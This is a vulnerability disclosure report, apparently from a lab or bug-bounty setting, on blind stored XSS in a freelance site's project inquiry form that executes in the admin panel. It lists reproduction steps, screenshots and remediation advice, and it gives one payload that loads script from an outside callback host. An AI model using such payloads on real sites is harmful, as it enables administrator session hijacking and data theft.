## Title
Blind Stored XSS in Freelance Project Inquiries

## Description
**Affected URL:** https://freelance.pwnedbox.site/

The project inquiry form stores user-supplied content from fields such as Full Name, Phone, and Message. Improper output encoding in the administrative inquiry panel allows stored HTML and JavaScript to execute when an administrator opens a submitted inquiry. Execution in a separate administrative browser is consistent with Blind XSS.

## Steps to Reproduce
1. Visit the affected website and open the Contact section.
2. Enter a test XSS payload into an affected inquiry field using your authorized lab callback endpoint.
3. Complete the remaining required fields and submit the inquiry.
4. Confirm that the application acknowledges the submission.
5. Sign in to the authorized lab admin interface at https://freelance.pwnedbox.site/admin/login.php.
6. Open the submitted inquiry and verify script execution using the test callback dashboard.

**Payload Used:**

```html
'"><script src=https://xss.report/c/yash0801></script>
```

## POC (Proof of Concept)

**Screenshot 1 – XSS Test Input in the Project Inquiry Form**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/743dc0dc-a59c-4bca-b729-6d994a7eacd9" />

**Screenshot 2 – Successful Inquiry Submission Confirmation**

<img width="958" height="506" alt="image" src="https://github.com/user-attachments/assets/71182abb-fac4-4d3e-aec4-41bce686e039" />

**Screenshot 3 – Lab Administrative Authentication Page**

<img width="959" height="506" alt="image" src="https://github.com/user-attachments/assets/ff8048bd-4668-481d-8ede-07b58cce3698" />

**Screenshot 4 – Submitted Inquiry Loaded in the Administrative Dashboard**

<img width="959" height="503" alt="image" src="https://github.com/user-attachments/assets/a23df30b-e0a0-4018-8d74-48f1c94f3674" />

**Screenshot 5 – Callback Evidence from the Administrative Inquiry Page**

<img width="959" height="502" alt="image" src="https://github.com/user-attachments/assets/890c9be3-5eec-4c29-8026-07d84279d2dc" />

**Screenshot 6 – Injected Markup and Script Execution Evidence in the DOM**

<img width="959" height="504" alt="image" src="https://github.com/user-attachments/assets/91620852-5b2b-4fa8-aac2-c2e4b88425cf" />

## Impact
- Injected JavaScript may execute within an authenticated administrator's browser.
- Information available to scripts on the affected page, including accessible browser storage, could be exposed.
- Unauthorized administrative actions may be possible depending on application permissions and security controls.

## Remediation
- Apply context-aware output encoding to all user-controlled inquiry fields. In PHP HTML contexts, use `htmlspecialchars()` with appropriate flags and encoding.
- Treat inquiry fields as plain text and use allowlist-based HTML sanitization wherever rich HTML is explicitly required.
- Avoid relying on blacklists of HTML tags or JavaScript functions, as these do not reliably prevent XSS.
- Use a restrictive Content Security Policy and a WAF such as Cloudflare as additional defense-in-depth measures, not substitutes for secure rendering.
